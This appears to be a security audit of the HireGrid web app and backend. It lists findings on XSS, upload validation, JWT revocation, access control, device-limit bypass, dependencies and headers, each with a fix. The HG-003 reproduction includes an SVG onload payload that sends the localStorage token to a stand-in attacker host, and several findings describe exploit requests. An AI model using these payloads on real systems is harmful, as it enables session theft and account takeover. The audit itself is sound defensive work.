# HireGrid_WebVersion — Cybersecurity & Vulnerability Audit (`SECURITY_AUDIT.md`)

**Audit Date:** 2026-12-28  
**Scope:** `HireGrid_WebVersion/hire_grid/`, `HireGrid_WebVersion/hire_grid_backend/`, `HireGrid_WebVersion/HireGridX/` network/auth client, root deployment configs (strictly excluding `agent/` and `docs/`).  
**Standard:** OWASP Top 10:2025, OWASP API Security Top 10, static code inspection, live Playwright probing, and safe unit tests.  
**Note on Secret Redaction:** No `.env` values, passwords, JWT secrets, database URLs, or Firebase keys are disclosed in this report.

---

## Executive Security Summary

HireGrid_WebVersion is **not ready for production**. While several security controls exist (Helmet, CORS allowlist helper, `bcrypt` dependency, `express-rate-limit`, HMAC payment verification patterns, and platform RBAC guards in `platformHelper.js` tested by `cm_rbac_platform.test.js`), critical flaws break authentication boundaries, enable Stored XSS in exam content and uploads, leak paid content, and crash core security features such as `/auth/logout` and JWT `token_version` revocation.

- **Confirmed Security Vulnerabilities:** **10** (`HG-003`, `HG-004`, `HG-005`, `HG-006`, `HG-007`, `HG-008`, `HG-009`, `HG-010`, `HG-023`, `HG-025`, plus `HG-038` / `HG-012` SSE CORS) -> **12 Confirmed security-category findings** (`HG-003`–`HG-010`, `HG-012` SSE CORS component, `HG-023`, `HG-025`, `HG-038`).
- **Strongly Suspected / Unverified Remote Risks:** **1** (`HG-024` remote Firebase Firestore security rules & client-side API key usage; remote rules cannot be audited from the repository alone).
- **Verified Limitation:** `npm audit --omit=dev --json` failed inside the network-isolated sandbox (`403 Forbidden` to `registry.npmjs.org`); dependency advisories were cross-checked via web search against exact `package-lock.json` versions (`vite`, `express`, `multer`, `nodemailer`, `mermaid`, `dompurify`, `react-router-dom`).

---

## Detailed Security Findings

### Finding ID: HG-003

**Title:** Stored Cross-Site Scripting (XSS) via Unsanitized SVG and Mermaid HTML Injection  
**Category:** Security (OWASP A05:2025 / Injection & XSS)  
**Severity:** P0  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid/src/components/common/SvgDiagram.jsx`, `HireGrid_WebVersion/hire_grid/src/components/common/MathText.jsx`  
**Line number:** `SvgDiagram.jsx:136`; `MathText.jsx:14, 38`  
**Evidence:**  
- `SvgDiagram.jsx:136` renders question/option SVG strings directly with `dangerouslySetInnerHTML` without passing through `DOMPurify.sanitize()` (even though `dompurify` `3.4.12` is installed in `hire_grid/package.json`).  
- `MathText.jsx:14` configures Mermaid with `securityLevel: "loose"` and line 38 injects generated Mermaid SVG markup via `dangerouslySetInnerHTML` without sanitization.  
**Problem:** Active HTML/SVG event handlers (`onload`, `onerror`, `<script>`, `<foreignObject>`) and Mermaid click/HTML payloads execute in the browser origin whenever a question, option, explanation, or preview is rendered.  
**Impact:** Any malicious or compromised Content Manager/admin (or tampered database question payload) can execute arbitrary JavaScript in every student's and administrator's browser, read `localStorage.getItem("token")` (`HG-010`), hijack sessions, initiate fraudulent actions, or exfiltrate PII.  
**Reproduction:** Insert `<svg onload="fetch('https://attacker.invalid/?t='+localStorage.token)">` into a question `image` / `svgCode` field or diagram option and open the exam/preview view.  
**Recommended solution:**  
1. Sanitize all SVG payloads in `SvgDiagram.jsx` using `DOMPurify.sanitize(svg, { USE_PROFILES: { svg: true, svgFilters: true }, FORBID_TAGS: ['script', 'foreignObject'], FORBID_ATTR: ['onload', 'onerror', 'onclick'] })` or render inside a sandboxed `<iframe sandbox="">` / `<img>` data URI without script execution.  
2. Set `securityLevel: "strict"` in `MathText.jsx` and sanitize Mermaid SVG output with `DOMPurify.sanitize(..., { USE_PROFILES: { svg: true } })`.  
**Verification:** Render test payloads containing `<script>`, `<svg onload=...>`, and `javascript:` links in Mermaid nodes and confirm DOMPurify strips executable tags/attributes with zero script execution in DevTools.

---

### Finding ID: HG-004

**Title:** Bypassable File Upload Validation on `/local-upload` & Broken WebP / Path Traversal Guards  
**Category:** Security (OWASP A01/A05:2025)  
**Severity:** P0  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid_backend/src/modules/storage/storage.routes.js`, `HireGrid_WebVersion/hire_grid_backend/src/services/storage.service.js`  
**Line number:** `storage.routes.js:52-57, 74`; `storage.service.js:104-116, 213`  
**Evidence:**  
- `storage.routes.js:52-57` only invokes `validateFile()` if `fileSize` query parameter is supplied. Omitting `fileSize` skips extension, MIME, and magic-byte validation when uploading raw buffers to `/local-upload`, allowing `.html` or `.svg` uploads served from `/uploads`.  
- `storage.service.js:104-116` calls `readFileSignature(buffer, 4)` and immediately checks `sig.length > 8` for WebP RIFF headers, making the condition permanently false and breaking legitimate WebP validation.  
- `storage.service.js:213` `deleteFile()` constructs paths without verifying canonical `path.resolve(...)` stays inside the configured `uploads/` base directory.  
**Problem:** Attackers or compromised operators can upload executable HTML/SVG files for same-origin Stored XSS or delete arbitrary server files if relative path segments reach `deleteFile()`.  
**Impact:** Same-origin Stored XSS token theft, server disk abuse, or arbitrary file deletion on ephemeral/local storage hosts.  
**Reproduction:** `PUT /api/storage/local-upload?fileName=poc.html` without `fileSize` query param writes an HTML file served back from `/uploads/poc.html`.  
**Recommended solution:** Unconditionally enforce `validateFile()` using actual `req.body.length` (never trust query `fileSize`), restrict allowed extensions/magic bytes to `png/jpg/webp` (fixing the 12-byte RIFF+WEBP signature slice), serve uploads with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff` (or exclusively from a separate R2 CDN origin), and enforce `path.resolve(baseDir, safeKey).startsWith(path.resolve(baseDir) + path.sep)` in `deleteFile()`.  
**Verification:** Attempt uploads of `.html`, `.svg`, spoofed `image/png` with HTML body, omitted `fileSize`, and `../../` delete paths; confirm all return HTTP 400/403.

---

### Finding ID: HG-005

**Title:** Device-Limit Bypass via Client Header, Broken JWT Algorithm Option, Dead `token_version` Check, & Crashing Logout  
**Category:** Security (OWASP A07:2025 Authentication Failures)  
**Severity:** P0  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid_backend/src/modules/auth/auth.service.js`, `HireGrid_WebVersion/hire_grid_backend/src/middlewares/auth.middleware.js`, `HireGrid_WebVersion/hire_grid_backend/src/modules/auth/auth.repository.js`  
**Line number:** `auth.service.js:18, 284, 320`; `auth.middleware.js:28-34`  
**Evidence:**  
- `auth.service.js:284`: `const bypassDeviceLimit = isTrustedApp === true || isApp === true || platform === "app";` grants unlimited device-limit bypass solely because a client passes `?platform=app` or `x-platform: app`, ignoring whether `x-app-key` (`APP_API_KEY`) was verified.  
- `auth.middleware.js:28`: `jwt.verify(token, JWT_SECRET, { algorithm: JWT_ALGORITHM })` uses singular `algorithm` instead of `jsonwebtoken`'s required plural `algorithms: [JWT_ALGORITHM]`.  
- `auth.middleware.js:30`: Checks `if (req.user && decoded.token_version ...)` **before** line 33 (`req.user = decoded;`), making the `req.user` check always falsy (dead code). Simultaneously `generateToken` (`auth.service.js:18`) omits `token_version`.  
- `auth.service.js:320`: `logout()` calls `authRepo.incrementTokenVersion(userId)`, which does not exist in `auth.repository.js`.  
**Problem:** Any web client can bypass multi-device restrictions with a trivial query param/header; JWT verification uses an invalid option key; logout crashes with `TypeError`; and stolen 7-day JWTs cannot be invalidated on logout or password reset.  
**Impact:** Complete failure of session revocation (stolen tokens remain valid up to 7 days), broken account logout, and unauthorized multi-device account sharing.  
**Reproduction:** Call `/api/auth/google` with header `x-platform: app` without `x-app-key`; inspect `auth.middleware.js:28-33` for `algorithm` typo and pre-assignment `req.user` read.  
**Recommended solution:**  
1. Require verified `req.isTrustedApp === true` (constant-time `crypto.timingSafeEqual` check on `APP_API_KEY`) before setting `bypassDeviceLimit`.  
2. Change `{ algorithm: JWT_ALGORITHM }` to `{ algorithms: [JWT_ALGORITHM] }` in `auth.middleware.js`.  
3. Include `token_version` in `generateToken`, implement `incrementTokenVersion(userId)` in `auth.repository.js`, and query/compare current DB `token_version` inside `authenticate` after verifying `decoded`.  
**Verification:** Unit-test `authenticate` with an incremented DB `token_version` and mismatched `alg` token (`RS256`/none); call `POST /api/auth/logout` and verify old token returns 401.

---

### Finding ID: HG-006

**Title:** Missing Authorization on Revision Test Start & Infinite Score/XP Replay on Submit  
**Category:** Security (OWASP A01:2025 Broken Access Control & Business Logic Abuse)  
**Severity:** P0  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid_backend/src/modules/revision/revision.controller.js`  
**Line number:** `384-415`, `550-650`  
**Evidence:**  
- `startRevisionTest` (`384-415`) fetches and serves revision topic MCQs without calling `verifyUserItemAccess()`.  
- `submitRevisionTest` (`550-650`) scores the session, adds XP/leaderboard metrics, and returns `correctAnswers`, yet never deletes or marks the `revision_sessions` row as `submitted`/`consumed`.  
**Problem:** Any authenticated non-premium student can start paid/locked revision modules by ID, see the questions, submit once to receive `correctAnswers`, and repeatedly re-submit the same `sessionId` with 100% correct answers to farm unlimited XP.  
**Impact:** Direct bypass of monetization/paywall controls and complete corruption of student XP and leaderboard rankings.  
**Reproduction:** Authenticate as a free student, call `POST /api/revision/start` with a locked `moduleId`, then call `POST /api/revision/submit` multiple times with the same `sessionId`.  
**Recommended solution:** Call `verifyUserItemAccess()` at the start of `startRevisionTest` (return 403 if denied); wrap `submitRevisionTest` in an atomic SQL transaction (`UPDATE revision_sessions SET status='submitted', submitted_at=$1 WHERE id=$2 AND user_id=$3 AND status='active' RETURNING *`) returning 409 if already submitted.  
**Verification:** Integration test confirming free user gets 403 on locked revision module and second submit on same `sessionId` returns 409 without adding XP.

---

### Finding ID: HG-007

**Title:** Client-Controlled Device Request Status/UserID & Exam Expiry / Repeat XP Exploitation  
**Category:** Security (OWASP A01/A04:2025)  
**Severity:** P0  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid_backend/src/modules/users/users.controller.js`, `HireGrid_WebVersion/hire_grid_backend/src/modules/exam-attempts/exam-attempts.service.js`  
**Line number:** `users.controller.js` (`createDeviceRequest`); `exam-attempts.service.js:288-297, 409`  
**Evidence:**  
- `createDeviceRequest` reads `status` and `userId` from `req.body` instead of forcing `status: 'pending'` and `req.user.id`.  
- `submitExamAttempt` (`exam-attempts.service.js:288-297, 409`) does not reject attempts where `expires_at < Date.now()`, and grants full `xpEarned` on every re-attempt whenever `scorePercentage > prevScore` instead of awarding only the incremental XP delta (or enforcing attempt limits).  
**Problem:** A student can self-approve device unlock requests or file requests targeting other users, and can take an unlimited amount of time on timed exams or farm cumulative XP by intentionally scoring 10%, 20%, ..., 100%.  
**Impact:** Circumvention of device-binding security, arbitrary impersonation of device requests, and unfair exam/XP inflation.  
**Reproduction:** `POST /api/device-requests` with `{"status":"approved","deviceHash":"..."}`; submit an exam after `expires_at` has elapsed.  
**Recommended solution:** Hardcode `userId = req.user.id` and `status = 'pending'` in `createDeviceRequest`; in `submitExamAttempt`, reject (or mark expired / cap at `expires_at` + small grace window) when `Date.now() > attempt.expires_at`, and award only `Math.max(0, newXp - prevXp)` inside a DB transaction.  
**Verification:** Send `status: "approved"` to `POST /api/device-requests` and assert stored row has `status === "pending"` and `user_id === req.user.id`; assert expired exam submission is rejected.

---

### Finding ID: HG-008

**Title:** Unprotected Administrative Revision Question Bank Endpoints (`GET/POST/DELETE`)  
**Category:** Security (OWASP A01:2025 Broken Access Control)  
**Severity:** P0  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid_backend/src/routes/api.routes.js`  
**Line number:** `163-165`  
**Evidence:** Routes `GET`, `POST`, and `DELETE` on `/admin/revision-questions` (and `/:id`) pass through router-level `authenticate` (`api.routes.js:31`) but omit `authorize("admin", "content_manager")`.  
**Problem:** Vertical privilege escalation: any student with a valid JWT can read all revision question answers, inject arbitrary/XSS questions, or delete the entire admin revision question bank.  
**Impact:** Full compromise of revision bank confidentiality and integrity, plus Stored XSS pivot into students/admins viewing those questions.  
**Reproduction:** Call `GET /api/admin/revision-questions` or `DELETE /api/admin/revision-questions/:id` with a standard student `Authorization: Bearer <token>`.  
**Recommended solution:** Add `authorize("admin", "content_manager")` (plus `validateContentManagerPlatformAccess`) to all `/admin/revision-questions*` routes.  
**Verification:** Extend `tests/rbac_security.test.js` to assert HTTP 403 for student tokens on GET, POST, and DELETE `/api/admin/revision-questions`.

---

### Finding ID: HG-009

**Title:** Content Manager Platform RBAC Fail-Open (`!user` & Omitted `platform` Bypass)  
**Category:** Security (OWASP A01:2025 Broken Access Control)  
**Severity:** P0  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid_backend/src/utils/platformHelper.js`  
**Line number:** `244`, `271-276`  
**Evidence:**  
- `platformHelper.js:244`: `validateContentManagerPlatformAccess(user, targetPlatform, existingPlatform)` returns `true` when `!user` (fail-open).  
- `platformHelper.js:271-276`: Only validates `targetPlatform` if truthy; if `req.body.platform` is omitted (which defaults in SQL/services to `"both"`), a `web`-only or `app`-only Content Manager passes validation and creates cross-platform `"both"` exams, branches, or missions.  
**Problem:** Restricted Content Managers can escape platform sandboxing (`web` vs `app`), and any bug passing `null` user succeeds instead of denying access.  
**Impact:** Cross-platform privilege escalation in multi-channel publishing (`HireGrid` Web vs `HireGridX` Mobile).  
**Reproduction:** As a `web`-only Content Manager, POST a new module or mission omitting `platform` from JSON body; row saves with `"both"`.  
**Recommended solution:** Return/throw `403` when `!user` (fail-closed), normalize omitted `targetPlatform` to `"both"` on creation, and require explicit `allowed_platforms === "all"` to create/modify `"both"` targets.  
**Verification:** Add unit test cases to `tests/cm_rbac_platform.test.js` for `user=null` and `targetPlatform=undefined` under `cmWeb`/`cmApp`.

---

### Finding ID: HG-010

**Title:** Long-Lived JWTs Stored in `localStorage` & Placeholder Production `VITE_API_URL`  
**Category:** Security / Configuration (OWASP A02/A07:2025)  
**Severity:** P0  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid/src/lib/authGuard.js`, `src/lib/api.js:1-3`, `src/pages/student/StudentAuth.jsx`, `src/pages/admin/AdminAuth.jsx`, `.env` (runtime observed)  
**Line number:** `api.js:1-3` (plus all token reads/writes across `authGuard.js` and Auth pages)  
**Evidence:**  
- Live Playwright execution proved the running Vite frontend attempts requests to `https://your-backend-domain.onrender.com/health` and `/api/branches/active` (`net::ERR_NAME_NOT_RESOLVED`), showing `.env` in `hire_grid/` currently contains a placeholder `VITE_API_URL`.  
- All 7-day student and admin JWTs are persisted in browser `localStorage` (`localStorage.getItem("token")`), immediately readable by any XSS (`HG-003`, `HG-004`).  
**Problem:** Local frontend runtime points to a dead placeholder domain, and storing privileged admin/student JWTs in `localStorage` makes token theft trivial if any script executes in the origin.  
**Impact:** Total denial of service on misconfigured builds and trivial full-account takeover (including Admin console) from any XSS bug.  
**Reproduction:** Run Vite dev server locally; observe network errors to `your-backend-domain.onrender.com`. Inspect DevTools Application -> Local Storage after login.  
**Recommended solution:** Store auth tokens in `HttpOnly`, `Secure`, `SameSite=Strict` cookies set by the backend (with short-lived access tokens + rotating refresh tokens and CSRF protection), and validate `VITE_API_URL` during build/CI to forbid placeholder domains (`your-backend-domain`).  
**Verification:** Confirm cookies carry `HttpOnly; Secure; SameSite=Strict` flags and `document.cookie` / `localStorage` contain no bearer JWTs.

---

### Finding ID: HG-012 (Security Aspect — Wildcard CORS on SSE)

**Title:** Wildcard `Access-Control-Allow-Origin: *` Header on Authenticated SSE Stream  
**Category:** Security (OWASP A02:2025 Security Misconfiguration)  
**Severity:** P1  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid_backend/src/services/realtime.service.js`, `src/routes/api.routes.js`  
**Line number:** `realtime.service.js:54-60, 99`; `api.routes.js:31, 175`  
**Evidence:** SSE response headers explicitly set `"Access-Control-Allow-Origin": "*"`, bypassing `src/config/cors.js` origin allowlisting. At the same time, router-level `authenticate` (`api.routes.js:31`) rejects `EventSource` query tokens with `401` and `usedTickets` blacklists the 7-day JWT on line `54`.  
**Problem:** Breaks real-time updates for valid clients while setting permissive wildcard CORS response headers.  
**Impact:** Broken real-time functionality and weakened origin isolation on SSE stream responses.  
**Reproduction:** Inspect `realtime.service.js:99` (`Access-Control-Allow-Origin: *`) and open an `EventSource` connection against `/api/realtime/stream?token=...` (`401`).  
**Recommended solution:** Apply the `corsOptions` origin validator on `/realtime/stream`, and switch `EventSource` auth to short-lived single-use opaque tickets generated from a separate endpoint (never reuse 7-day login JWTs in `usedTickets` or URL query strings).  
**Verification:** Connect `EventSource` with a valid short-lived ticket from an allowed origin (`200`), verify rejected disallowed origins, and confirm reconnect with a fresh ticket succeeds.

---

### Finding ID: HG-023

**Title:** Vulnerable/Misplaced Dependencies (`razorpay` Server SDK in Frontend, `multer 2.2.0`, `mermaid 11.16.0`, `nodemailer 9.0.3`, `react-router-dom 7.18.1`)  
**Category:** Security / Dependencies (OWASP A03:2025 Software Supply Chain Failures)  
**Severity:** P1  
**Confidence:** Confirmed  
**Affected file:** `HireGrid_WebVersion/hire_grid/package.json` & `package-lock.json`; `HireGrid_WebVersion/hire_grid_backend/package.json` & `package-lock.json`  
**Line number:** `hire_grid/package.json:22`; lockfile verified versions  
**Evidence:**  
- `hire_grid/package.json` declares `"razorpay": "^2.9.9"` (locked `2.9.9`), a Node.js server SDK never imported by any browser component.  
- Backend `package-lock.json` locks `multer` at `2.2.0` (affected by CVE-2026-5038 / CVE-2026-77037 file-descriptor/disk DoS on aborted uploads, fixed in `>= 2.3.0`) and `nodemailer` at `9.0.3` (addressparser/parser advisory history; upgrade to latest patched).  
- Frontend `package-lock.json` locks `mermaid` at `11.16.0` (CVE-2026-71437 Prototype Pollution & CVE-2026-71436 XYChart DoS; fixed in `11.16.1`) and `react-router-dom` at `7.18.1` (check CVE-2026-139996 context through `7.18.5`).  
- *Limitation:* `npm audit --omit=dev --json` was blocked inside the network-isolated sandbox (`403 Forbidden`), so full transitive CVE checks could not complete locally.  
**Problem:** Unpatched dependency versions expose upload DoS and prototype pollution surfaces, while a server SDK bloats client manifests.  
**Impact:** Service availability risk from aborted multipart uploads and potential client-side parser/diagram compromise.  
**Reproduction:** Inspect `package-lock.json` locked versions (`2.2.0`, `11.16.0`, `9.0.3`, `7.18.1`) and `hire_grid/package.json:22`.  
**Recommended solution:** Remove `razorpay` from `hire_grid/package.json`; upgrade `multer >= 2.3.0`, `mermaid >= 11.16.1`, `react-router-dom >= 7.18.5+`, and `nodemailer` latest; enable blocking `npm audit --omit=dev --audit-level=high` in CI (removing `|| echo`).  
**Verification:** Run `npm audit --omit=dev --audit-level=high` in CI and assert exit code `0`.

---

### Finding ID: HG-024

**Title:** Legacy Hybrid Firebase Client Configuration & Firestore Dual-Write Paths  
**Category:** Security / Architecture  
**Severity:** P1  
**Confidence:** Strongly suspected  
**Affected file:** `HireGrid_WebVersion/hire_grid/firebase-applet-config.json`, `src/firebase.js`, `src/pages/student/StudentDashboard.jsx`, `src/components/admin/AdminModulesTab.jsx:900-935`  
**Line number:** `firebase-applet-config.json:1-10`; `AdminModulesTab.jsx:880-935`  
**Evidence:** Repository tracks `firebase-applet-config.json` (containing public web `apiKey` — redacted) and `src/firebase.js` alongside active Firestore SDK calls (`getDocs`, `setDoc`, `deleteDoc` on `users`, `modules`, `scores`) inside `AdminModulesTab.jsx` and `StudentDashboard.jsx` (even though `.catch(() => {})` swallows failures).  
**Problem:** Dual-backend code creates split authorization surfaces. If Firestore security rules in the external Firebase project remain permissive, browser clients could read/modify `users` or `scores` directly via the tracked Firebase project ID. Remote Firebase rules were not accessible for verification.  
**Impact:** Potential direct database tampering/leakage outside backend RBAC if Firestore cloud rules remain open.  
**Reproduction:** Extract project identifiers from `firebase-applet-config.json` and check live Firestore read/write rules in Firebase Console.  
**Recommended solution:** Remove all legacy Firebase/Firestore SDK code once PostgreSQL parity is confirmed, lock down Firestore rules to `allow read, write: if false;` in Firebase Console, and rotate/restrict the web API key if Firebase Auth is no longer used.  
**Verification:** Confirm Firestore Security Rules deny all reads/writes and remove `src/firebase.js` imports.

---

### Finding ID: HG-025 & HG-038

**Title:** Broken Security Headers (`frameAncestors` CamelCase, `'unsafe-inline'`), Invalid Root `vercel.json` & Ephemeral Local Storage Default  
**Category:** Security / Infrastructure (OWASP A02:2025)  
**Severity:** P1 (`HG-025`), P2 (`HG-038` CSP/header hardening)  
**Confidence:** Confirmed  
**Affected file:** `vercel.json:1-79` (repo root), `HireGrid_WebVersion/hire_grid/vercel.json`, `HireGrid_WebVersion/hire_grid_backend/.env.example:38`, `src/config/security.js`  
**Line number:** Root `vercel.json:28-32`; `.env.example:38`  
**Evidence:** Root `vercel.json` contains JavaScript syntax (`process.env.NODE_ENV`, `//` comments — invalid JSON), includes `'unsafe-inline'` in `script-src`, and writes `frameAncestors 'none'` (invalid camelCase CSP keyword ignored by browsers instead of `frame-ancestors 'none'`). Meanwhile `HireGrid_WebVersion/hire_grid/vercel.json` defines no CSP/HSTS/XFO headers at all, and `.env.example` sets `STORAGE_PROVIDER=local`.  
**Problem:** Deployment header hardening either fails JSON parsing (root `vercel.json`) or omits headers (`hire_grid/vercel.json`), leaving frontend assets without effective CSP `frame-ancestors` or clickjacking protection, while local uploads vanish on Render restarts.  
**Impact:** Missing clickjacking/XSS defense-in-depth headers and data loss on uploaded exam diagrams.  
**Reproduction:** Validate root `vercel.json` with a JSON parser (fails on comments/expressions) and inspect response headers on deployed Vercel routes (`hire_grid/vercel.json`).  
**Recommended solution:** Delete or replace orphaned root `vercel.json`; place valid JSON security headers (`Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY`, `Referrer-Policy`, valid kebab-case CSP `frame-ancestors 'none'` without `'unsafe-inline'` scripts) inside `HireGrid_WebVersion/hire_grid/vercel.json`; enforce `STORAGE_PROVIDER=s3` (Cloudflare R2) in production env validation.  
**Verification:** Inspect live HTTP headers with `curl -I` and verify zero JSON parse errors on `vercel.json`.

---

## Suspicious / Unprotected Endpoint Highlight Table

| Route | Method | Issue | File |
|---|---|---|---|
| `/api/admin/revision-questions*` | GET, POST, DELETE | Missing `authorize("admin", "content_manager")` (`HG-008`) | `src/routes/api.routes.js:163-165` |
| `/api/storage/local-upload` | PUT | Skips `validateFile()` if `fileSize` omitted (`HG-004`) | `src/modules/storage/storage.routes.js:52` |
| `/api/realtime/stream` | GET | Blocked by `authenticate` for `EventSource`, `usedTickets` poisons JWT, CORS `*` (`HG-012`) | `src/routes/api.routes.js:31,175`, `realtime.service.js:54,99` |
| `/api/auth/google` | POST | Device-limit bypass via `platform === "app"` header/query without key (`HG-005`) | `src/modules/auth/auth.service.js:284` |
| `/api/auth/logout` | POST | Crashes calling missing `authRepo.incrementTokenVersion` (`HG-005`) | `src/modules/auth/auth.service.js:320` |
| `/api/revision/start` & `/submit` | POST | Missing access check + repeatable submit XP farm (`HG-006`) | `src/modules/revision/revision.controller.js:384-415,550-650` |
| `/api/device-requests` | POST | Trusts client `status` and `userId` (`HG-007`) | `src/modules/users/users.controller.js` |
| `/api/exam-attempts/:id/submit` | POST | Ignores `expires_at`, repeatable XP delta abuse (`HG-007`) | `src/modules/exam-attempts/exam-attempts.service.js:288,409` |
